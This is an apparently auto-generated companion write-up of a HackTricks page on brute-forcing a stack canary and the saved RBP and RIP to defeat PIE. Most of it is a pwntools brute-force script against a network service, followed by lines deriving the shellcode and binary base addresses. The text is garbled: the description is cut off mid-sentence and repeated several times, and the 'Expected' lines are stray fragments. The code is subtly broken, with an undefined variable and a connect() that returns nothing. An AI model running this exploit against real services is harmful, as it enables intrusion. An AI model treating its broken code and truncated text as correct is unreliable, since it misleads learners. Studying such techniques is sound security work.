# BF Addresses in the Stack

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-12DDB464B8D8EA7E`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/common-binary-protections-and-bypasses/pie/bypassing-canary-and-pie.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/pie/bypassing-canary-and-pie.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case. {% endhint %} To brute-force the RBP and the RIP from the binary you can figure out that a val

## Concept

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case. {% endhint %} To brute-force the RBP and the RIP from the binary you can figure out that a val

## Objective

Reproduce the documented solution for BF Addresses in the Stack and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Brute-Force Addresses
- Brute-Force Addresses (command 2)
- Brute-Force Addresses (command 3)

## Tools

python, pwntools, checksec, objdump

## Phases

### exploitation: Brute-Force Addresses

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
from pwn import *

def connect():
    r = remote("localhost", 8788)

def get_bf(base):
    canary = ""
    guess = 0x0
    base += canary

    while len(canary) < 8:
        while guess != 0xff:
            r = connect()

            r.recvuntil("Username: ")
            r.send(base + chr(guess))

            if "SOME OUTPUT" in r.clean():
                print "Guessed correct byte:", format(guess, '02x')
                canary += chr(guess)
                base += chr(guess)
                guess = 0x0
                r.close()
                break
            else:
                guess += 1
                r.close()

    print "FOUND:\\x" + '\\x'.join("{:02x}".format(ord(c)) for c in canary)
    return base
    
# CANARY BF HERE
canary_offset = 1176
base = "A" * canary_offset
print("Brute-Forcing canary")
base_canary = get_bf(base) #Get yunk data + canary
CANARY = u64(base_can[len(base_canary)-8:]) #Get the canary

# PIE BF FROM HERE
print("Brute-Forcing RBP")
base_canary_rbp = get_bf(base_canary)
RBP = u64(base_canary_rbp[len(base_canary_rbp)-8:])
print("Brute-Forcing RIP")
base_canary_rbp_rip = get_bf(base_canary_rbp)
RIP = u64(base_canary_rbp_rip[len(base_canary_rbp_rip)-8:])
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

### exploitation: Brute-Force Addresses (command 2)

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
INI_SHELLCODE = RBP - 1152
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

### exploitation: Brute-Force Addresses (command 3)

In order to bypass the PIE you need to leak some address. And if the binary is not leaking any addresses the best to do it is to brute-force the RBP and RIP saved in the stack in the vulnerable function.\ For example, if a binary is protected using both a canary and PIE, you can start brute-forcing the canary, then the next 8 Bytes (x64) will be the saved RBP and the next 8 Bytes will be the saved RIP. {% hint style="success" %} It's supposed that the return address inside the stack belongs to t

```python
elf.address = RIP - (RIP & 0xfff)
```

**Expected:** return address inside the stack belongs to the main binary code, which, if the vulnerability is located in the binary code, will usually be the case.

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/common-binary-protections-and-bypasses/pie/bypassing-canary-and-pie.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/common-binary-protections-and-bypasses/pie/bypassing-canary-and-pie.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
